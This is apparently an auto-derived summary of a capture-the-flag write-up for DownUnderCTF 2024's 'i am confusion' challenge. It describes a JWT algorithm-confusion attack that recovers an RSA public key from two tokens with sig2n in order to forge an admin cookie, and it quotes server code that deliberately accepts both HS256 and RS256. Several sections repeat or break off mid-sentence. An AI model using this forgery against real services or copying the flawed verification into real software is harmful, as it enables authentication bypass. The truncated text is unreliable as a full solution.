# i am confusion

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D9689A78BB324C59`
> Repository: siunam321/CTF-Writeups
> Original path: DownUnderCTF-2024/web/i-am-confusion/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/DownUnderCTF-2024/web/i-am-confusion/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** DownUnderCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 113 solves / 166 points Author: @richighimi Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 113 solves / 166 points Author: @richighimi Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for i am confusion and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation

## Tools

burpsuite, python, file, openssl, docker

## Phases

### enumeration: Enumeration

Index page: When we go to /, it redirected us to /login.html, which means we need to be authenticated. However, there's an unusual note: I have your application under control Emu. How silly of you to use such an easy hardcoded secret. I have now added support to use a key pair so that only I can control the admin panel. GG. - Love, Hex Bug Hmm... Looks like someone already compromised the web server? Anyway, let's try to login to an account that doesn't exist for testing: When we logged in, it'l

```bash
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/i-am-confusion)-[2024.07.09|15:23:40(HKT)]
└> file *
package.json: JSON text data
server.js:    JavaScript source, ASCII text
```

**Expected:** const express = require('express')
const app = express()
[...]
app.post('/login', (req,res) => {
  var username = req.body.username
  var password = <REDACTED_SECRET>

  if (/^admin$/i.test(username)) {
    res.status(400).send("Username taken");
    return;
  }
  [...]
});
...
[...]
const jwt = require('jsonwebtoken')
const cookieParser = require('cookie-parser')
var fs = require('fs')
[...]
// algs
const verifyAlg = { algorithms: ['HS256','RS256'] }
const signAlg = { algorithm:'RS256' }

// keys
// change these back once confirmed working
const privateKey = <REDACTED_SECRET>'keys/priv.key')
const publicKey = fs.readFileSync('keys/pubkeyrsa.pem')
const certificate = fs.readFileSync('keys/fullchain.pem')
[...]
app.get('/admin.html', (req, res) => {
  var cookie = req.cookies;
  jwt.verify(cookie['auth'], publicKey, verifyAlg, (err, decoded_jwt) => {
    if (err) {
      res.status(403).send("403 -.-");
    } else if (decoded_jwt['user'] == 'admin') {
      res.sendFile(path.join(__dirname, 'admin.html')) // flag!
    } else {
      res.status(403).sendFile(path.join(__dirname, '/public/hehe.html'))
    }
  })
})
...
// keys
// change these back once confirmed working
const privateK

### exploitation: Exploitation

Moreover, we can get the public RSA key in another way. To do so, we can mathematically calculates one or more potential values of RSA's n via a tool called rsa_sign2n. More conveniently, PortSwigger already prepared a Docker image for us to use this tool: To use this tool, we'll first get 2 JWTs. We can do that by just logging in: In the above output, only one of these matches the value of n used by the server's key. For each potential value, the script outputs: A Base64-encoded PEM key in both

```bash
docker run --rm -it portswigger/sig2n
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/i-am-confusion)-[2024.07.09|16:07:33(HKT)]
└> docker run --rm -it portswigger/sig2n 'eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJ1c2VyIjoiYW55dGhpbmciLCJpYXQiOjE3MjA1MTA1MDF9.LBTuIu_R9_WkMOrWxdnbuZ3Zc6jK8ON69KEyOMqL536S-sRaLuRhk4d9H4eLMLGusoRKVkk5q32jXSCX4z7cmVJj3Zr6BXBx4s3M_BHXhQCoVRgZec7-LusiWAx-_o82bZKde45nzKwZJSy_lyCcze0Wyx8hHtQeKqL6DqYJYAjgqCd9_IFmShT1ZORmpn8y0kJ9gt__b2mApiEjuGCDCiDUjZ5mGlAwc2cZpEbfb0Wunk4nSyqJERyguIwZtflXGm8dP8ACYrZTVQwrOGc9CuGS44x8w1QrsZ2eqnHQE7PeTYLWaX8ftGuv25p4QeayAga5qDDwOq0zYFYi2VyOLA' 'eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJ1c2VyIjoiYW55dGhpbmcxIiwiaWF0IjoxNzIwNTEyNDM5fQ.ARTbUf03O2BnikymXkO6xo3sd528P7BovAVeDGUYI6t1680PRxY8QROwyIIW6KoQbKLaDLaz7l96CWZMb08rJLBt4HAUtbxbowcwiSgy95cFPuDp7O5KMa2vCmB_AJvSTtn6aORfNzC8PfaBQHqc81Q7ffgLkjrGrzTZsIg2FJ8tOVtLHuzP4eSr5TSPNRcIYsvoAdU21ZRBOwbhbckyxjLOGp157w_IsM2DlzSZ9pKVwQj7ILxKa9D-iFP-mn9-H27_chRF9YVqJUB61UbXG64sBIaUD9aN-Rf2TX1qTpWfQlJ2jtWI-CK1NyMQ8XgHg-RuT6v09QjyKBSV8wylYw'
[...]
...
Found n with multiplier 10:
    [...]
    Base64 encoded pkcs1 key: LS0tLS1CRUdJTiBSU0EgUFVCTElDIEtFWS0tLS0tCk1JSUJDZ0tDQVFFQXJqeWJOTlMzU1Q4VmZVb0FJaHZsWkp0TnM5dGcwSzIrYkFweU50Y1d2R0QvYlJFSm5JMXE

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `DownUnderCTF-2024/web/i-am-confusion/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/DownUnderCTF-2024/web/i-am-confusion/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
